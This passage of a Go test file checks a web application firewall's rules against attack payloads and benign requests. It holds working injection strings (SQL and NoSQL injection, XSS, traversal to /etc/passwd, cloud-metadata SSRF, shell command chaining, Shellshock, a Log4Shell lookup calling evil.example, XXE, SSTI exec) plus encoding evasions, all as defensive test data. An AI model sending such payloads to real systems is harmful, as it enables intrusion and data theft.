		{name: "01-sqli-union", method: "GET", target: "/items?id=1'+UNION+SELECT+username,password+FROM+users--", route: "items", wantRuleIDs: []string{"sql-union"}},
		{name: "02-sqli-tautology", method: "POST", target: "/login", route: "login", media: "application/json", body: `{"user":"admin' OR '1'='1","pass":"x"}`, wantRuleIDs: []string{"sqli-tautology"}},
		{name: "03-sqli-time-blind", method: "GET", target: "/search?q=1'+AND+SLEEP(5)--", route: "search", wantRuleIDs: []string{"sqli-time-blind"}},
		{name: "04-sqli-comment", method: "GET", target: "/items?id=1/**/OR/**/1=1", route: "items", wantRuleIDs: []string{"sqli-tautology"}},
		{name: "05-sqli-stacked-ddl", method: "POST", target: "/api/run", route: "api/run", media: "application/json", body: `{"id":"1; DROP TABLE users;--"}`, wantRuleIDs: []string{"sqli-stacked-ddl"}},
		{name: "06-xss-script-tag", method: "GET", target: "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", route: "search", wantRuleIDs: []string{"script-element"}},
		{name: "07-xss-svg-tag", method: "POST", target: "/comment", route: "comment", media: "application/json", body: `{"text":"<svg><animate onbegin=alert(1)>"}`, wantRuleIDs: []string{"xss-dangerous-tag", "xss-event-handler"}},
		{name: "08-xss-math-tag", method: "POST", target: "/comment", route: "comment", media: "application/json", body: `{"text":"<math><maction actiontype=statusline>click</maction></math>"}`, wantRuleIDs: []string{"xss-dangerous-tag"}},
		{name: "09-xss-active-uri", method: "GET", target: "/redirect?next=javascript:alert(1)", route: "redirect", wantRuleIDs: []string{"active-uri"}},
		{name: "10-lfi-traversal", method: "GET", target: "/files/../../../../etc/passwd", route: "files/../../../../etc/passwd", wantRuleIDs: []string{"parent-directory", "lfi-sensitive-files"}},
		{name: "11-lfi-stream-wrapper", method: "GET", target: "/view?page=php://filter/convert.base64-encode/resource=index.php", route: "view", wantRuleIDs: []string{"lfi-stream-wrapper"}},
		{name: "12-ssrf-internal", method: "POST", target: "/fetch", route: "fetch", media: "application/json", body: `{"url":"http://127.0.0.1:8080/admin"}`, wantRuleIDs: []string{"ssrf-loopback-link-local"}},
		{name: "13-ssrf-cloud-metadata", method: "POST", target: "/fetch", route: "fetch", media: "application/json", body: `{"url":"http://169.254.169.254/latest/meta-data/"}`, wantRuleIDs: []string{"ssrf-cloud-metadata"}},
		{name: "14-rce-cmd-chain", method: "GET", target: "/ping?host=127.0.0.1;cat+/etc/passwd", route: "ping", wantRuleIDs: []string{"rce-shell-command"}},
		{name: "15-rce-shellshock", method: "GET", target: "/", route: "", headers: http.Header{"User-Agent": {"() { :; }; /bin/bash -c 'id'"}}, wantRuleIDs: []string{"rce-shellshock"}},
		{name: "16-java-log4shell", method: "GET", target: "/api", route: "api", headers: http.Header{"X-Api-Version": {"${jndi:ldap://evil.example/a}"}}, wantRuleIDs: []string{"java-jndi-lookup"}},
		{name: "17-protocol-ssti", method: "GET", target: "/render?tpl=%3C%25%3D+7*7+%25%3E", route: "render", wantRuleIDs: []string{"protocol-ssti"}},
		{name: "18-protocol-xxe", method: "POST", target: "/xml", route: "xml", media: "application/xml", body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`, wantRuleIDs: []string{"protocol-xxe-entity"}},
		{name: "19-nosql-json", method: "POST", target: "/api/login", route: "api/login", media: "application/json", body: `{"username":"admin","password":{"$ne":""}}`, wantRuleIDs: []string{"sqli-nosql-operator"}},
		{name: "20-cookie-sqli", method: "GET", target: "/account", route: "account", headers: http.Header{"Cookie": {"session=abc' UNION SELECT 1,2,3--"}}, wantRuleIDs: []string{"sql-union"}},
	}

	benign := []sample{
		{name: "benign-search", method: "GET", target: "/search?q=quarterly+sales+report&page=2&sort=desc", route: "search"},
		{name: "benign-json-profile", method: "POST", target: "/api/profile", route: "api/profile", media: "application/json", body: `{"name":"Alice O'Connor","bio":"Software engineer working on union negotiations & select committees","email":"alice@example.com"}`},
		{name: "benign-form-contact", method: "POST", target: "/contact", route: "contact", media: "application/x-www-form-urlencoded", body: "name=Bob+Smith&message=Hello%2C+please+call+me+at+555-0199.+Thanks%21"},
		{name: "benign-browser-headers", method: "GET", target: "/dashboard", route: "dashboard", headers: http.Header{
			"Host":            {"localhost:8080"},
			"Referer":         {"http://localhost:3000/home"},
			"User-Agent":      {"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"},
			"Accept":          {"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
			"Accept-Language": {"en-US,en;q=0.9"},
			"Accept-Encoding": {"gzip, deflate, br"},
			"Sec-Fetch-Mode":  {"navigate"},
			"Sec-Ch-Ua":       {`"Chromium";v="128", "Not;A=Brand";v="24"`},
			"Cookie":          {"theme=dark; session_id=9f8e7d6c5b4a"},
		}},
		{name: "benign-notes-json", method: "POST", target: "/api/notes", route: "api/notes", media: "application/json", body: `{"title":"Meeting Notes (2026-12-28)","body":"Discussed 2+2=4, file paths like docs/guide.md, price $100, and CSS color: #fff;"}`},
	}

	run := func(tc sample) Event {
		t.Helper()
		// Default policy: waf=detect, threshold=5, wafParanoia=1.
		e := &Engine{layers: map[string]string{}, cache: map[string]*policy{}}
		var bodyReader io.Reader
		if tc.body != "" {
			bodyReader = strings.NewReader(tc.body)
		}
		r := httptest.NewRequest(tc.method, tc.target, bodyReader)
		if tc.media != "" {
			r.Header.Set("Content-Type", tc.media)
		}
		for k, vals := range tc.headers {
			for _, v := range vals {
				r.Header.Add(k, v)
			}
		}
		w := httptest.NewRecorder()
		allowed := allowedRequest(e, w, r, "lab", "site", tc.route)
		if !allowed || w.Code != http.StatusOK {
			t.Fatalf("%s: default detect policy unexpectedly blocked request (allowed=%v status=%d)", tc.name, allowed, w.Code)
		}
		view := e.Events(state.Identity{Global: true}, "")
		if len(view.Events) != 1 {
			t.Fatalf("%s: expected 1 event, got %d", tc.name, len(view.Events))
		}
		return view.Events[0]
	}

	detected := 0
	for _, tc := range attacks {
		ev := run(tc)
		if ev.Action != "detected" || ev.Score < 5 {
			t.Errorf("missed attack %s: action=%s score=%d matches=%+v", tc.name, ev.Action, ev.Score, ev.Matches)
			continue
		}
		detected++
		for _, wantID := range tc.wantRuleIDs {
			found := false
			for _, m := range ev.Matches {
				if m.ID == wantID {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("attack %s: expected rule %q in matches %+v", tc.name, wantID, ev.Matches)
			}
		}
	}
	if detected != len(attacks) {
		t.Fatalf("default policy detected %d/%d attacks, want %d/%d", detected, len(attacks), len(attacks), len(attacks))
	}

	for _, tc := range benign {
		ev := run(tc)
		if ev.Action != "allowed" || len(ev.Matches) != 0 || ev.Score != 0 {
			t.Errorf("benign false positive %s: action=%s score=%d matches=%+v", tc.name, ev.Action, ev.Score, ev.Matches)
		}
	}
}

func TestWAFNormalizationEvasionsAndLimits(t *testing.T) {
	p1, view := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":1}`}, "", "")
	if view.Invalid {
		t.Fatal("paranoia 1 policy invalid")
	}
	p2, view2 := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":2}`}, "", "")
	if view2.Invalid {
		t.Fatal("paranoia 2 policy invalid")
	}

	evasions := []struct {
		name       string
		path       string
		query      string
		body       string
		wantRuleID string
	}{
		{
			name:       "json-slash-escape-ssrf-metadata",
			path:       "/fetch",
			body:       `{"url":"http:\/\/169.254.169.254\/latest\/meta-data\/"}`,
			wantRuleID: "ssrf-cloud-metadata",
		},
		{
			name:       "json-slash-escape-lfi-passwd",
			path:       "/read",
			body:       `{"path":"\/etc\/passwd"}`,
			wantRuleID: "lfi-sensitive-files",
		},
		{
			name:       "json-slash-escape-lfi-stream-wrapper",
			path:       "/read",
			body:       `{"uri":"php:\/\/filter\/resource=index.php"}`,
			wantRuleID: "lfi-stream-wrapper",
		},
		{
			name:       "json-quote-escape-nosql",
			path:       "/api/query",
			body:       `{"raw":"{\"$ne\":\"\"}"}`,
			wantRuleID: "sqli-nosql-operator",
		},
		{
			name:       "html-entity-named-xss",
			path:       "/search",
			query:      "q=&lt;script&gt;alert(1)&lt;/script&gt;",
			wantRuleID: "script-element",
		},
		{
			name:       "html-entity-numeric-decimal-xss",
			path:       "/comment",
			body:       `{"text":"&#60;script&#62;alert(1)&#60;/script&#62;"}`,
			wantRuleID: "script-element",
		},
		{
			name:       "html-entity-numeric-hex-svg-event",
			path:       "/comment",
			body:       `{"text":"&#x3c;svg onload=alert(1)&#x3e;"}`,
			wantRuleID: "xss-dangerous-tag",
		},
		{
			name:       "html-entity-double-encoded-xss",
			path:       "/comment",
			body:       `{"text":"&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;"}`,
			wantRuleID: "script-element",
		},
		{
			name:       "repeated-slash-lfi-path",
			path:       "////etc////passwd",
			wantRuleID: "lfi-sensitive-files",
		},
		{
			name:       "repeated-slash-traversal",
			path:       "/files/..///..///etc///shadow",
			wantRuleID: "parent-directory",
		},
		{
			name:       "sqli-inline-comment-tautology",
			path:       "/items",
			query:      "id=1/**/OR/**/1=1",
			wantRuleID: "sqli-tautology",
		},
		{
			name:       "sqli-inline-comment-union",
			path:       "/items",
			query:      "id=1'/*bypass*/UNION/*x*/SELECT/**/1,2--",
			wantRuleID: "sql-union",
		},
		{
			name:       "percent-encoded-sql-comment",
			path:       "/items",
			query:      "id=1%2f**%2fOR%2f**%2f1%3d1",
			wantRuleID: "sqli-tautology",
		},
	}

	for _, tc := range evasions {
		t.Run(tc.name, func(t *testing.T) {
			matches, score := p1.inspectRE2(tc.path, tc.query, tc.body, nil)
			if score < p1.Threshold {
				t.Fatalf("expected score >= %d, got %d (matches=%+v)", p1.Threshold, score, matches)
			}
			found := false
			for _, m := range matches {
				if m.ID == tc.wantRuleID {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("expected rule %q to match, got %+v", tc.wantRuleID, matches)
			}
		})
	}

	// Preserve URL schemes when collapsing repeated slashes.
	if got := normalizeInput("http://169.254.169.254//latest///meta-data/", false, 1024); got != "http://169.254.169.254/latest/meta-data/" {
		t.Fatalf("unexpected scheme-preserving slash collapse: got %q", got)
	}
	if got := normalizeInput("file:///etc////passwd", false, 1024); got != "file:///etc/passwd" {
		t.Fatalf("unexpected file:// slash collapse: got %q", got)
	}
	// Unclosed /* (such as Accept: */*) must not be folded.
	accept := "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
	if got := normalizeInput(accept, false, 1024); got != accept {
		t.Fatalf("unclosed /* modified: got %q want %q", got, accept)
	}

	// Raw target matching must still trigger sqli-comment-probe at paranoia 2 even though norm folds /*...*/.
	matches, _ := p2.inspectRE2("/search", "q=abc'/*comment*/", "", nil)
	foundCommentProbe := false
	for _, m := range matches {
		if m.ID == "sqli-comment-probe" {
			foundCommentProbe = true
			break
		}
	}
	if !foundCommentProbe {
		t.Fatalf("expected sqli-comment-probe to match raw SQL comment at paranoia 2, got %+v", matches)
	}

	// Enforce byte limit cap on every normalization pass (no memory amplification).
	const capBytes = 64
	oversized := strings.Repeat("&acE;", 100)
	if got := normalizeInput(oversized, false, capBytes); len(got) > capBytes {
		t.Fatalf("normalizeInput exceeded limit %d: got %d bytes", capBytes, len(got))
	}
}

func TestWAFBaselineExpandedRules(t *testing.T) {
	// Verify embedded bundle compilation, schema=1, updated version, and preserved existing IDs.
	var rawBundle WAFBundle
	if err := json.Unmarshal(embeddedWAFBundleJSON, &rawBundle); err != nil {
		t.Fatalf("unmarshal embedded bundle: %v", err)
	}
	if rawBundle.Schema != 1 {
		t.Fatalf("expected schema 1, got %d", rawBundle.Schema)
	}
	b := embeddedWAFBundle()
	if b.version == "" || b.version == "2026.12.0" {
		t.Fatalf("expected updated embedded bundle version, got %q", b.version)
	}
	ruleIDs := make(map[string]bool, len(b.rules))
	for _, r := range b.rules {
		ruleIDs[r.id] = true
	}
	for _, requiredID := range []string{
		"script-element", "active-uri", "xss-event-handler", "xss-dangerous-tag", "xss-dom-sink",
		"sql-union", "sqli-tautology", "sqli-time-blind", "sqli-stacked-ddl", "sqli-schema-probe",
		"sqli-nosql-operator", "sqli-comment-probe", "sqli-strict-keywords",
		"parent-directory", "lfi-sensitive-files", "lfi-stream-wrapper",
		"rce-shell-command", "rce-command-subst", "rce-shellshock", "rce-code-eval", "strict-shell-metachars",
		"ssrf-cloud-metadata", "ssrf-loopback-link-local", "ssrf-private-network", "ssrf-internal-scheme",
		"protocol-xxe-entity", "protocol-ssti", "protocol-crlf-injection", "protocol-null-byte",
		"java-jndi-lookup", "java-ognl-spel",
	} {
		if !ruleIDs[requiredID] {
			t.Fatalf("missing expected rule ID %q in embedded bundle", requiredID)
		}
	}

	p1, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":1}`}, "", "")
	p2, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":2}`}, "", "")

	hasRule := func(matches []Match, id string) bool {
		for _, m := range matches {
			if m.ID == id {
				return true
			}
		}
		return false
	}

	// SSRF paranoia 1: loopback and link-local targets.
	for _, payload := range []string{
		`{"url":"http://127.0.0.1/admin"}`,
		`{"url":"http://localhost:8080/internal"}`,
		`{"url":"http://[::1]/metrics"}`,
		`{"url":"http://0.0.0.0:9000/"}`,
		`{"url":"http://169.254.1.10/status"}`,
	} {
		matches, _ := p1.inspectRE2("/fetch", "", payload, nil)
		if !hasRule(matches, "ssrf-loopback-link-local") {
			t.Errorf("expected ssrf-loopback-link-local to match %s, got %+v", payload, matches)
		}
	}
	// Non-matching benign domain with localhost prefix.
	if matches, _ := p1.inspectRE2("/fetch", "", `{"url":"http://localhost.example.com/ok"}`, nil); hasRule(matches, "ssrf-loopback-link-local") {
		t.Errorf("unexpected ssrf-loopback-link-local match on public domain: %+v", matches)
	}

	// SSRF paranoia 2: RFC1918 private networks (not active at paranoia 1).
	for _, payload := range []string{
		`{"url":"http://10.0.0.1/internal"}`,
		`{"url":"http://172.16.0.1:8080/api"}`,
		`{"url":"http://172.31.255.10/api"}`,
		`{"url":"http://192.168.1.1/router"}`,
	} {
		if matches, _ := p1.inspectRE2("/fetch", "", payload, nil); hasRule(matches, "ssrf-private-network") {
			t.Errorf("ssrf-private-network should not trigger at paranoia 1 for %s", payload)
		}
		if matches, _ := p2.inspectRE2("/fetch", "", payload, nil); !hasRule(matches, "ssrf-private-network") {
			t.Errorf("expected ssrf-private-network at paranoia 2 for %s, got %+v", payload, matches)
		}
	}
	for _, publicIP := range []string{
		`{"url":"http://172.15.0.1/ok"}`,
		`{"url":"http://172.32.0.1/ok"}`,
	} {
		if matches, _ := p2.inspectRE2("/fetch", "", publicIP, nil); hasRule(matches, "ssrf-private-network") {
			t.Errorf("unexpected ssrf-private-network match on non-RFC1918 IP %s: %+v", publicIP, matches)
		}
	}

	// NoSQL operators at paranoia 1 and automatic inheritance when saved wafCategories has ["sqli"].
	sqliOnly, _ := resolve(map[string]string{"*": `{"waf":"block","wafCategories":["sqli"]}`}, "", "")
	for _, op := range []string{"$ne", "$gt", "$gte", "$lt", "$lte", "$regex", "$where", "$exists"} {
		body := `{"filter":{"` + op + `":"x"}}`
		if matches, _ := sqliOnly.inspectRE2("/api/search", "", body, nil); !hasRule(matches, "sqli-nosql-operator") {
			t.Errorf("expected sqli-nosql-operator under sqli category for %s, got %+v", op, matches)
		}
	}

	// Broadened XSS event handlers beyond the original 13.
	for _, payload := range []string{
		`<div onpointerenter=alert(1)>`,
		`<details open onbeforetoggle=alert(1)>`,
		`<body onpageshow=alert(1)>`,
		`<span onmouseenter=alert(1)>`,
	} {
		if matches, _ := p1.inspectRE2("/comment", "", payload, nil); !hasRule(matches, "xss-event-handler") {
			t.Errorf("expected xss-event-handler to match %s, got %+v", payload, matches)
		}
	}

	// Extended SSTI syntaxes.
	for _, payload := range []string{
		`<%= 7*7 %>`,
		`#{7*7}`,
		`#{system('id')}`,
		`{% set x = 7*7 %}`,
		`${T(java.lang.Runtime).getRuntime().exec('id')}`,
		`${''.getClass().forName('java.lang.Runtime')}`,
	} {
		if matches, _ := p1.inspectRE2("/render", "", payload, nil); !hasRule(matches, "protocol-ssti") {
			t.Errorf("expected protocol-ssti to match %s, got %+v", payload, matches)
		}
	}
}
